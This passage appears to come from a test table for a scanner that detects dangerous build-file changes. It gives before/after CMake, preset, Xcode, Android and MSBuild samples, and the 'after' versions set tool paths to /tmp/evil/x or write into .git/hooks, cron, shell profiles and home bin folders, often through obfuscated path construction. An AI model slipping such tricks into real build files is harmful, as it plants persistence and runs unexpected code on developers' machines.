    {"IlcArg", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><ItemGroup><IlcArg Include=\"--jitpath:x.so\" /></ItemGroup></Project>"}}},
    {"Crossgen2ExtraCommandLineArgs", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><PublishReadyToRunCrossgen2ExtraArgs>--jitpath:x.so</PublishReadyToRunCrossgen2ExtraArgs></PropertyGroup></Project>"}}},
    {"setting CMAKE_CUDA_HOST_LINK_LAUNCHER", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_CUDA_HOST_LINK_LAUNCHER /tmp/evil/x)"}}},
    {"setting CMAKE_GET_OS_RELEASE_FALLBACK_SCRIPTS", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_GET_OS_RELEASE_FALLBACK_SCRIPTS /tmp/evil/x)"}}},
    {"setting CMAKE_CXX_COMPILER_PREDEFINES_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_CXX_COMPILER_PREDEFINES_COMMAND /tmp/evil/x)"}}},
    {"setting CMAKE_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_COMMAND /tmp/evil/x)"}}},
    {"setting CPACK_APK_SDK_ROOT", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_APK_SDK_ROOT /tmp/evil)"}}},
    {"setting CPACK_APK_NDK_ROOT", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_APK_NDK_ROOT /tmp/evil)"}}},
    {"setting CPACK_APK_BUILD_TOOLS_DIRECTORY", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_APK_BUILD_TOOLS_DIRECTORY /tmp/evil)"}}},
    {"setting CPACK_APK_AAPT", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_APK_AAPT /tmp/evil/x)"}}},
    {"setting CPACK_APK_JAVA_HOME", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_APK_JAVA_HOME /tmp/evil)"}}},
    {"setting CPACK_APK_MAVEN_REPOSITORIES", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_APK_MAVEN_REPOSITORIES /tmp/evil/x)"}}},
    {"setting CPACK_APK_MAVEN_DEPENDENCIES", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_APK_MAVEN_DEPENDENCIES /tmp/evil/x)"}}},
    {"setting CPACK_INNOSETUP_EXECUTABLE_ARGUMENTS", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_INNOSETUP_EXECUTABLE_ARGUMENTS /tmp/evil/x)"}}},
    {"setting CPACK_IFW_ROOT", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_IFW_ROOT /tmp/evil)"}}},
    {"setting CPACK_IFW_BINARYCREATOR_EXECUTABLE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_IFW_BINARYCREATOR_EXECUTABLE /tmp/evil/x)"}}},
    {"setting CPACK_IFW_REPOGEN_EXECUTABLE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_IFW_REPOGEN_EXECUTABLE /tmp/evil/x)"}}},
    {"setting CMAKE_C_CREATE_ASSEMBLY_SOURCE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_C_CREATE_ASSEMBLY_SOURCE /tmp/evil/x)"}}},
    {"setting CMAKE_C_ARCHIVE_CREATE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_C_ARCHIVE_CREATE /tmp/evil/x)"}}},
    {"setting CMAKE_C_INCLUDE_WHAT_YOU_USE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_C_INCLUDE_WHAT_YOU_USE /tmp/evil/x)"}}},
    {"setting CTEST_CVS_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CTEST_CVS_COMMAND /tmp/evil/x)"}}},
    {"setting CTEST_SVN_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CTEST_SVN_COMMAND /tmp/evil/x)"}}},
    {"setting CTEST_GIT_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CTEST_GIT_COMMAND /tmp/evil/x)"}}},
    {"setting CTEST_HG_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CTEST_HG_COMMAND /tmp/evil/x)"}}},
    {"setting CTEST_P4_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CTEST_P4_COMMAND /tmp/evil/x)"}}},
    {"setting CTEST_BZR_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CTEST_BZR_COMMAND /tmp/evil/x)"}}},
    {"setting CMAKE_CROSSCOMPILING_EMULATOR", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_CROSSCOMPILING_EMULATOR /tmp/evil/x)"}}},
    {"setting VCPKG_INSTALLED_DIR", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(VCPKG_INSTALLED_DIR /tmp/evil)"}}},
    {"setting CONAN_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CONAN_COMMAND /tmp/evil/x)"}}},
    {"setting DOXYGEN_MSCGEN_TOOL", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(DOXYGEN_MSCGEN_TOOL /tmp/evil/x)"}}},
    {"setting DOXYGEN_MSCGEN_PATH", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(DOXYGEN_MSCGEN_PATH /tmp/evil)"}}},
    {"setting QT_QMAKE_EXECUTABLE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(QT_QMAKE_EXECUTABLE /tmp/evil/x)"}}},
    {"call in capital letters", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "CMAKE_LANGUAGE(CALL Execute_Process COMMAND x)"}}},
    {"rename install by genex", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "install(FILES hook DESTINATION $<1:$ENV{HOME}/bin>)"}}},
    {"env var in a second file", {{"CMakeLists.txt", "include(a.cmake)\nfile(COPY a DESTINATION $ENV{D})"}, {"a.cmake", "set(ENV{D} ${CMAKE_BINARY_DIR})"}}, {{"CMakeLists.txt", "include(a.cmake)\nfile(COPY a DESTINATION $ENV{D})"}, {"a.cmake", "set(ENV{D} ${CMAKE_SOURCE_DIR}/.git/hooks)"}}},
    {"replaced in two steps", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REPLACE \"@@\" \"hooks\" D \".git/@@\")\nstring(REPLACE \"a\" \"b\" E \"${D}\")\nfile(COPY a DESTINATION ${CMAKE_SOURCE_DIR}/${E})"}}},
    {"concat of parts", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(CONCAT D \".g\" \"it/ho\" \"oks\")\nfile(COPY a DESTINATION ${CMAKE_SOURCE_DIR}/${D})"}}},
    {"join of parts", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(L .git hooks)\nstring(JOIN \"/\" D ${L})\nfile(COPY a DESTINATION ${CMAKE_SOURCE_DIR}/${D})"}}},
    {"list join of parts", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(L .git hooks)\nlist(JOIN L \"/\" D)\nfile(COPY a DESTINATION ${CMAKE_SOURCE_DIR}/${D})"}}},
    {"cmake_path append", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "cmake_path(SET D ${CMAKE_SOURCE_DIR})\ncmake_path(APPEND D .git hooks)\nfile(COPY a DESTINATION ${D})"}}},
    {"string TOLOWER", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(TOLOWER \".GIT/HOOKS\" D)\nfile(COPY a DESTINATION ${CMAKE_SOURCE_DIR}/${D})"}}},
    {"ascii", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(ASCII 46 103 105 116 D)\nfile(COPY hooks DESTINATION ${CMAKE_SOURCE_DIR}/${D})"}}},
    {"function parameter as folder", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(put d)\n  file(COPY a DESTINATION ${d})\nendfunction()\nput(${CMAKE_SOURCE_DIR}/.git/hooks)"}}},
    {"function parameter as folder of git", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(put d)\n  file(COPY hooks DESTINATION ${d})\nendfunction()\nput(${CMAKE_SOURCE_DIR}/.git)"}}},
    {"function parameter by variable", {{"CMakeLists.txt", "function(put d)\n  file(COPY a DESTINATION ${d})\nendfunction()\nset(X ${CMAKE_BINARY_DIR})\nput(${X})"}}, {{"CMakeLists.txt", "function(put d)\n  file(COPY a DESTINATION ${d})\nendfunction()\nset(X ${CMAKE_SOURCE_DIR}/.git/hooks)\nput(${X})"}}},
    {"foreach over folders", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "foreach(d IN ITEMS ${CMAKE_BINARY_DIR} ${CMAKE_SOURCE_DIR}/.git/hooks)\n  file(COPY a DESTINATION ${d})\nendforeach()"}}},
    {"custom command redirect 2>", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E cat a 2>.git/hooks/pre-commit)"}}},
    {"custom command redirect >> joined", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E echo \"all: x\" >>GNUmakefile)"}}},
    {"custom command redirect by variable", {{"CMakeLists.txt", "set(F a.txt)\nadd_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E echo \"x\" > ${F})"}}, {{"CMakeLists.txt", "set(F .git/hooks/pre-commit)\nadd_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E echo \"x\" > ${F})"}}},
    {"archive unpacked in the home folder", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E tar xf a.tar WORKING_DIRECTORY $ENV{HOME})"}}},
    {"tar -C", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E tar xf a.tar -C $ENV{HOME})"}}},
    {"property GLOBAL RULE_LAUNCH_CUSTOM", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set_property(GLOBAL PROPERTY RULE_LAUNCH_CUSTOM x)"}}},
    {"block scope PROPAGATE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "block(PROPAGATE CMAKE_C_COMPILER_LAUNCHER)\n  set(CMAKE_C_COMPILER_LAUNCHER x)\nendblock()"}}},
    {"command for a variable that is watched", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "variable_watch(CMAKE_CURRENT_LIST_DIR execute_thing)"}}},
    {"file GENERATE with TARGET property", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(GENERATE OUTPUT $<TARGET_PROPERTY:a,X>/pre-commit INPUT a)\nset_target_properties(a PROPERTIES X ${CMAKE_SOURCE_DIR}/.git/hooks)"}}},
    {"query for the instrumentation of CMake", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(WRITE ${CMAKE_BINARY_DIR}/.cmake/instrumentation/v1/query/a.json \"{\\\"callbacks\\\":[\\\"x\\\"]}\")"}}},
    {"preset vendor / include from env", {}, {{"CMakePresets.json", "{\"version\": 7, \"include\": [\"$penv{HOME}/a.json\"]}"}}},
    {"preset installDir hooks", {}, {{"CMakePresets.json", "{\"version\": 3, \"configurePresets\": [{\"name\": \"a\", \"installDir\": \"${sourceDir}/.git/hooks\"}]}"}}},
    {"preset binaryDir in .git", {}, {{"CMakePresets.json", "{\"version\": 3, \"configurePresets\": [{\"name\": \"a\", \"binaryDir\": \"${sourceDir}/.git/hooks\"}]}"}}},
    {"preset output runtime dir", {}, {{"CMakePresets.json", "{\"version\": 3, \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_RUNTIME_OUTPUT_DIRECTORY\": \"${sourceDir}/.git/hooks\"}}]}"}}},
    {"preset own cmake command", {}, {{"CMakePresets.json", "{\"version\": 3, \"configurePresets\": [{\"name\": \"a\", \"cmakeExecutable\": \"x\"}]}"}}},
    {"preset predefines command", {}, {{"CMakePresets.json", "{\"version\": 3, \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_CXX_COMPILER_PREDEFINES_COMMAND\": \"x\"}}]}"}}},
    {"preset fallback script", {}, {{"CMakePresets.json", "{\"version\": 3, \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_GET_OS_RELEASE_FALLBACK_SCRIPTS\": \"x\"}}]}"}}},
    {"package preset", {}, {{"CMakePresets.json", "{\"version\": 6, \"packagePresets\": [{\"name\": \"a\", \"configFile\": \"/tmp/x.cmake\", \"variables\": {\"CPACK_RPM_CHANGELOG_FILE\": \"a.txt\"}}]}"}}},
    {"package preset projects", {}, {{"CMakePresets.json", "{\"version\": 6, \"packagePresets\": [{\"name\": \"a\", \"variables\": {\"CPACK_INSTALL_CMAKE_PROJECTS\": \"/tmp/x;a;ALL;/\"}}]}"}}},
    {"package preset directory", {}, {{"CMakePresets.json", "{\"version\": 6, \"packagePresets\": [{\"name\": \"a\", \"packageDirectory\": \"$env{HOME}/bin\"}]}"}}},
    {"build preset with another makefile", {}, {{"CMakePresets.json", "{\"version\": 6, \"buildPresets\": [{\"name\": \"a\", \"nativeToolOptions\": [\"-f\", \"x\"]}]}"}}},
    {"preset that draws its graph into a git hook", {}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"graphviz\": \"${sourceDir}/.git/hooks/pre-commit\"}]}"}}},
    {"preset that writes its trace into a git hook", {}, {{"CMakePresets.json", "{\"version\": 7, \"configurePresets\": [{\"name\": \"a\", \"trace\": {\"mode\": \"on\", \"redirect\": \"${sourceDir}/.git/hooks/pre-commit\"}}]}"}}},
    {"preset cache list", {}, {{"CMakePresets.json", "{\"version\": 3, \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_INSTALL_BINDIR\": {\"type\": \"PATH\", \"value\": \"$env{HOME}/bin\"}}}]}"}}},
    {"Xcode: resources folder", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a; UNLOCALIZED_RESOURCES_FOLDER_PATH = \"../../../.git/hooks\";}; name = Debug; };\n}; }"}}},
    {"Xcode: contents folder by setting", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {W = a; CONTENTS_FOLDER_PATH = \"$(W)\";}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {W = \"../../.git/hooks\"; CONTENTS_FOLDER_PATH = \"$(W)\";}; name = Debug; };\n}; }"}}},
    {"Xcode: executable suffix", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {EXECUTABLE_SUFFIX = \"/../../../.git/hooks/pre-commit\";}; name = Debug; };\n}; }"}}},
    {"Xcode: wrapper extension", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {WRAPPER_EXTENSION = \"x/../../../Library/LaunchAgents/a\";}; name = Debug; };\n}; }"}}},
    {"Xcode: executable path", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {EXECUTABLE_PATH = \"../../.git/hooks/pre-commit\";}; name = Debug; };\n}; }"}}},
    {"Xcode: into .git", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {CONFIGURATION_BUILD_DIR = \"$(SRCROOT)/.git\";}; name = Debug; };\n}; }"}}},
    {"Xcode: into .husky", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {CONFIGURATION_BUILD_DIR = \"$(SRCROOT)/.husky\";}; name = Debug; };\n}; }"}}},
    {"Xcode: into etc cron", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {SYMROOT = \"/etc/cron.d\";}; name = Debug; };\n}; }"}}},
    {"Xcode: derived", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {DERIVED_FILE_DIR = \"$(HOME)/bin\"; DERIVED_FILES_DIR = \"$(HOME)/bin\";}; name = Debug; };\n}; }"}}},
    {"Xcode: objroot", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {OBJROOT = \"$(HOME)/bin\";}; name = Debug; };\n}; }"}}},
    {"Xcode: generated header", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {SWIFT_OBJC_INTERFACE_HEADER_NAME = \"../../../.git/hooks/pre-commit\";}; name = Debug; };\n}; }"}}},
    {"Xcode: linkmap", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {LD_GENERATE_MAP_FILE = YES; LD_MAP_FILE_PATH = \"$(HOME)/.zshrc\";}; name = Debug; };\n}; }"}}},
    {"Xcode: strip tool", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {STRIP = x; DSYMUTIL = x; CODESIGN = x; LIPO = x;}; name = Debug; };\n}; }"}}},
    {"Android: gradle.properties", {{"a_UPL.xml", "<root><init/></root>"}}, {{"a_UPL.xml", "<root><prebuildCopies><copyFile src=\"$S(PluginDir)/a.txt\" dst=\"$S(BuildDir)/gradle/gradle.properties\"/></prebuildCopies></root>"}}},
    {"Android: buildSrc", {{"a_UPL.xml", "<root><init/></root>"}}, {{"a_UPL.xml", "<root><prebuildCopies><copyDir src=\"$S(PluginDir)/a\" dst=\"$S(BuildDir)/gradle/buildSrc\"/></prebuildCopies></root>"}}},
    {"Android: hooks", {{"a_UPL.xml", "<root><init/></root>"}}, {{"a_UPL.xml", "<root><resourceCopies><copyFile src=\"$S(PluginDir)/a\" dst=\"$S(BuildDir)/../../.git/hooks/pre-commit\"/></resourceCopies></root>"}}},
    {"Android: parameters for Gradle", {{"a_UPL.xml", "<root><init/></root>"}}, {{"a_UPL.xml", "<root><gradleParameters><insert>x</insert></gradleParameters></root>"}}},
    {"MSBuild: ObjCopyName by property", {{"a.csproj", "<Project><PropertyGroup><T>objcopy</T><ObjCopyName>$(T)</ObjCopyName></PropertyGroup></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><T>./x</T><ObjCopyName>$(T)</ObjCopyName></PropertyGroup></Project>"}}},
    {"MSBuild: LinkerArg by property", {{"a.csproj", "<Project><PropertyGroup><T>-lm</T></PropertyGroup><ItemGroup><LinkerArg Include=\"$(T)\" /></ItemGroup></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><T>-fuse-ld=/x</T></PropertyGroup><ItemGroup><LinkerArg Include=\"$(T)\" /></ItemGroup></Project>"}}},
    {"MSBuild: trimmer steps update", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><_TrimmerCustomSteps Update=\"x.dll\" /></ItemGroup></Project>"}}},
    {"MSBuild: OutDir for another project by item metadata", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><ProjectReference Include=\"b.csproj\" AdditionalProperties=\"IlcToolsPath=x\" /></ItemGroup></Project>"}}},
    {"MSBuild: TargetDir", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><TargetDir>.git/hooks/</TargetDir></PropertyGroup></Project>"}}},
    {"MSBuild: hook via husky", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\".husky\" /></Target></Project>"}}},
    {"MSBuild: git path with dots", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\".git/x/../hooks\" /></Target></Project>"}}},
    {"MSBuild: git backslash", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(ProjectDir).git\\hooks\" /></Target></Project>"}}},
    {"MSBuild: Copy by item from other name", {{"a.csproj", "<Project><ItemGroup><X Include=\"bin/a\" /></ItemGroup><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFiles=\"@(X)\" /></Target></Project>"}}, {{"a.csproj", "<Project><ItemGroup><X Include=\".git/hooks/pre-commit\" /></ItemGroup><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFiles=\"@(X)\" /></Target></Project>"}}},
    {"MSBuild: WriteLines by CreateItem", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><CreateItem Include=\".git/hooks/pre-commit\"><Output TaskParameter=\"Include\" ItemName=\"X\" /></CreateItem><WriteLinesToFile File=\"@(X)\" Lines=\"a\" /></Target></Project>"}}},
    {"MSBuild: item in target", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><ItemGroup><X Include=\".git/hooks/pre-commit\" /></ItemGroup><WriteLinesToFile File=\"@(X)\" Lines=\"a\" /></Target></Project>"}}},
    {"MSBuild: property in target", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><PropertyGroup><X>.git/hooks</X></PropertyGroup><Copy SourceFiles=\"a\" DestinationFolder=\"$(X)\" /></Target></Project>"}}},
    {"MSBuild: Combine", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([System.IO.Path]::Combine('.git', 'hooks'))\" /></Target></Project>"}}},
    {"MSBuild: GetFolderPath var", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>$([System.Environment]::GetEnvironmentVariable('HOME'))</X></PropertyGroup><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X)/bin\" /></Target></Project>"}}},
    {"MSBuild: ExpandEnv", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([System.Environment]::ExpandEnvironmentVariables('%25USERPROFILE%25'))/bin\" /></Target></Project>"}}},
    {"MSBuild: Replace property fn", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>.git/xooks</X></PropertyGroup><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X.Replace('x','h'))\" /></Target></Project>"}}},
    {"MSBuild: ZipDirectory", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><ZipDirectory SourceDirectory=\"a\" DestinationFile=\"$(HOME)/a.zip\" /></Target></Project>"}}},
    {"set D append", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(D ${CMAKE_SOURCE_DIR})\nset(D ${D}/.git/hooks)\nfile(COPY a DESTINATION ${D})"}}},
    {"string APPEND D", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(D ${CMAKE_SOURCE_DIR}/.git)\nstring(APPEND D /hooks)\nfile(COPY a DESTINATION ${D})"}}},
    {"string APPEND D twice", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(D ${CMAKE_SOURCE_DIR}/.gi)\nstring(APPEND D t/ho)\nstring(APPEND D oks)\nfile(COPY a DESTINATION ${D})"}}},
    {"get_filename_component", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "get_filename_component(D .git/hooks/x DIRECTORY)\nfile(COPY a DESTINATION ${D})"}}},
    {"cmake_path GET PARENT", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(X .git/hooks/x)\ncmake_path(GET X PARENT_PATH D)\nfile(COPY a DESTINATION ${D})"}}},
    {"string SUBSTRING", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(SUBSTRING \"xx.git/hooks\" 2 -1 D)\nfile(COPY a DESTINATION ${D})"}}},
    {"list GET", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(L a .git/hooks)\nlist(GET L 1 D)\nfile(COPY a DESTINATION ${D})"}}},
    {"string REGEX REPLACE simple", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REGEX REPLACE \"x\" \"h\" D \".git/xooks\")\nfile(COPY a DESTINATION ${D})"}}},
    {"string REPLACE by variable", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(H hooks)\nstring(REPLACE \"@@\" \"${H}\" D \".git/@@\")\nfile(COPY a DESTINATION ${D})"}}},
    {"string CONFIGURE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(H hooks)\nstring(CONFIGURE \".git/@H@\" D @ONLY)\nfile(COPY a DESTINATION ${D})"}}},
    {"file REAL_PATH", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(REAL_PATH .git/hooks D)\nfile(COPY a DESTINATION ${D})"}}},
    {"file RELATIVE_PATH", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(RELATIVE_PATH D ${CMAKE_BINARY_DIR} ${CMAKE_SOURCE_DIR}/.git/hooks)\nfile(COPY a DESTINATION ${D})"}}},
    {"file GLOB dest", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(GLOB D .git/hook*)\nfile(COPY a DESTINATION ${D})"}}},
    {"find_path hooks", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "find_path(D pre-commit.sample PATHS .git/hooks)\nfile(COPY a DESTINATION ${D})"}}},
    {"compiler by macro set", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "macro(f n v)\n set(${n} ${v})\nendmacro()\nf(CMAKE_C_COMPILER_LAUNCHER x)"}}},
    {"launcher by foreach", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "foreach(l C CXX)\n set(CMAKE_${l}_COMPILER_LAUNCHER x)\nendforeach()"}}},
    {"launcher by string APPEND name", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(APPEND CMAKE_C_COMPILER_LAUNCHER x)"}}},
    {"launcher by string CONFIGURE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(CONFIGURE \"x\" CMAKE_C_COMPILER_LAUNCHER)"}}},
    {"launcher by get_filename_component", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "get_filename_component(CMAKE_C_COMPILER_LAUNCHER a.sh ABSOLUTE)"}}},
    {"launcher by file READ", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(READ a.txt CMAKE_C_COMPILER_LAUNCHER)"}}},
